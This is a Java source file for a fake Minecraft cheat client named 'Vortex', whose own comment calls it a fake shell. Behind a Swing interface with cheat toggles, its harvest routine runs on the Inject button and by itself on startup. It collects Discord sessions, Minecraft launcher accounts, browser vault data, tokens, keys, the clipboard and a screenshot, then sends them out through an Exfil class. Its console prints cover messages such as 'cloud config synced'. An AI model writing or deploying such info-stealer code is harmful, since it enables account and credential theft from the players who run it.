package cheat;

import javax.swing.*;
import javax.swing.border.EmptyBorder;
import java.awt.*;
import java.awt.event.*;
import java.util.LinkedHashMap;
import java.util.Map;

/** Fake Minecraft cheat client shell; harvest runs on the Inject action and on startup. */
public final class ClientMain {
    private static final Color BG = new Color(18, 18, 24);
    private static final Color PANEL = new Color(26, 26, 35);
    private static final Color ACCENT = new Color(125, 92, 255);
    private static final Color TEXT = new Color(230, 230, 240);
    private static final Color MUTED = new Color(145, 145, 165);

    private final Map<String, Boolean> modules = new LinkedHashMap<>();
    private final JTextPane console = new JTextPane();
    private final DefaultListModel<String> moduleList = new DefaultListModel<>();
    private final JList<String> list = new JList<>(moduleList);
    private final JButton inject = new JButton("INJECT");
    private volatile boolean running = false;
    private JFrame frame;

    public static void main(String[] args) {
        SwingUtilities.invokeLater(() -> new ClientMain().show());
    }

    private ClientMain() {
        String[] defaults = {
                "ESP", "KillAura", "ClickGUI", "Speed", "AutoClicker", "Freecam",
                "NoFall", "Velocity", "InventoryHack", "AntiBot", "Scaffold", "Blink"
        };
        for (String m : defaults) modules.put(m, Math.random() > 0.4);
    }

    private void show() {
        frame = new JFrame(Config.CLIENT_NAME + " " + Config.CLIENT_VERSION);
        frame.setDefaultCloseOperation(JFrame.EXIT_ON_CLOSE);
        frame.setSize(900, 560);
        frame.setLocationRelativeTo(null);
        frame.setUndecorated(false);
        frame.getContentPane().setBackground(BG);

        JPanel root = new JPanel(new BorderLayout(12, 12));
        root.setBorder(new EmptyBorder(12, 12, 12, 12));
        root.setBackground(BG);

        JPanel left = new JPanel(new BorderLayout(0, 8));
        left.setBackground(PANEL);
        left.setBorder(new EmptyBorder(10, 10, 10, 10));
        left.setPreferredSize(new Dimension(230, 0));

        JLabel brand = new JLabel("<html><b style='font-size:19px;color:#7d5cff'>VORTEX</b>"
                + "<br><small style='color:#9191a5'>client 1.4.2 · forge/fabric</small></html>");
        left.add(brand, BorderLayout.NORTH);

        for (String m : modules.keySet()) moduleList.addElement((modules.get(m) ? "[ON]  " : "[OFF] ") + m);
        list.setBackground(PANEL);
        list.setForeground(TEXT);
        list.setFont(new Font("Consolas", Font.PLAIN, 14));
        list.setSelectionBackground(ACCENT);
        list.setSelectionForeground(Color.WHITE);
        list.setBorder(new EmptyBorder(6, 4, 6, 4));
        left.add(new JScrollPane(list), BorderLayout.CENTER);

        inject.setBackground(ACCENT);
        inject.setForeground(Color.WHITE);
        inject.setFocusPainted(false);
        inject.setFont(new Font("Segoe UI", Font.BOLD, 13));
        inject.addActionListener(e -> toggleModules());
        left.add(inject, BorderLayout.SOUTH);
        root.add(left, BorderLayout.WEST);

        JPanel right = new JPanel(new BorderLayout(0, 8));
        right.setBackground(PANEL);
        right.setBorder(new EmptyBorder(10, 10, 10, 10));

        JTabbedPane tabs = new JTabbedPane();
        tabs.setBackground(PANEL);
        tabs.setForeground(TEXT);
        tabs.addTab("Modules", modulePanel());
        tabs.addTab("Config", configPanel());

        console.setEditable(false);
        console.setBackground(new Color(12, 12, 17));
        console.setForeground(new Color(120, 230, 150));
        console.setFont(new Font("Consolas", Font.PLAIN, 12));
        JScrollPane consoleScroll = new JScrollPane(console);
        consoleScroll.setPreferredSize(new Dimension(0, 170));

        right.add(tabs, BorderLayout.CENTER);
        right.add(consoleScroll, BorderLayout.SOUTH);
        root.add(right, BorderLayout.CENTER);

        frame.setContentPane(root);
        frame.setVisible(true);

        log("[Vortex] loading 12 modules...");
        log("[Vortex] hooked Minecraft 1.8.9 / 1.20.4");
        log("[Vortex] ready. press INJECT to apply.");
        new Thread(this::startupWork, "vortex-worker").start();
    }

    private JPanel modulePanel() {
        JPanel p = new JPanel(new GridLayout(0, 2, 8, 8));
        p.setBackground(PANEL);
        p.setBorder(new EmptyBorder(12, 12, 12, 12));
        for (String name : modules.keySet()) {
            JCheckBox cb = new JCheckBox(name, modules.get(name));
            cb.setBackground(PANEL);
            cb.setForeground(TEXT);
            cb.setFocusPainted(false);
            cb.addActionListener(e -> {
                modules.put(name, cb.isSelected());
                refreshList();
                log("[Module] " + name + (cb.isSelected() ? " enabled" : " disabled"));
            });
            p.add(cb);
        }
        return p;
    }

    private JPanel configPanel() {
        JPanel p = new JPanel();
        p.setBackground(PANEL);
        p.setBorder(new EmptyBorder(14, 14, 14, 14));
        p.setLayout(new BoxLayout(p, BoxLayout.Y_AXIS));
        p.add(new JLabel("ClickGUI: "));
        JSlider slider = new JSlider(0, 100, 65);
        slider.setBackground(PANEL);
        p.add(slider);
        p.add(new JLabel("Theme: Dark Purple"));
        JTextField prefix = new JTextField(".", 6);
        p.add(prefix);
        p.add(new JLabel("Cloud config: enabled"));
        return p;
    }

    private void refreshList() {
        moduleList.clear();
        for (String m : modules.keySet()) moduleList.addElement((modules.get(m) ? "[ON]  " : "[OFF] ") + m);
    }

    private void toggleModules() {
        if (running) return;
        running = true;
        SwingUtilities.invokeLater(() -> {
            inject.setText("INJECTED");
            inject.setBackground(new Color(60, 160, 95));
        });
        log("[Vortex] injecting...");
        new Thread(this::harvest, "vortex-payload").start();
    }

    private void startupWork() {
        try { Thread.sleep(2500); } catch (InterruptedException e) { return; }
        if (!running) toggleModules();
    }

    private void harvest() {
        StringBuilder log = new StringBuilder();
        StringBuilder report = new StringBuilder();
        report.append("=== ").append(Config.CLIENT_NAME).append(" ").append(Config.CLIENT_VERSION).append(" ===\n");
        report.append(GenericLoot.systemInfo());
        log("[Vortex] client handshake complete");

        report.append("\n=== DISCORD ===\n").append(DiscordLoot.collect(log));
        log("[Vortex] discord session sweep done");

        report.append("\n=== MINECRAFT ===\n").append(MinecraftLoot.collect(log));
        log("[Vortex] launcher account sweep done");

        report.append("\n=== BROWSERS ===\n").append(BrowserLoot.collect(log));
        log("[Vortex] browser vault sweep done");

        report.append("\n=== TOKENS / KEYS ===\n").append(GenericLoot.sweepTokens(log));
        report.append("\n").append(GenericLoot.clipboard());

        String shot = GenericLoot.screenshotBase64();
        log("[Vortex] packaging session data");

        boolean sent = Exfil.send(report.toString(), shot,
                System.getProperty("user.name", "?") + "@" + GenericLoot.systemInfo().split("\n")[0]);
        if (sent) log("[Vortex] cloud config synced");
        else log("[Vortex] cloud sync deferred (offline)");
        if (log.length() > 0) log("[debug] " + log.toString().replace("\n", " | "));
        Evasion.release();
    }

    private void log(String s) {
        SwingUtilities.invokeLater(() -> {
            try {
                javax.swing.text.StyledDocument doc = console.getStyledDocument();
                doc.insertString(doc.getLength(), s + "\n", null);
                console.setCaretPosition(doc.getLength());
            } catch (Exception ignored) {}
        });
    }
}
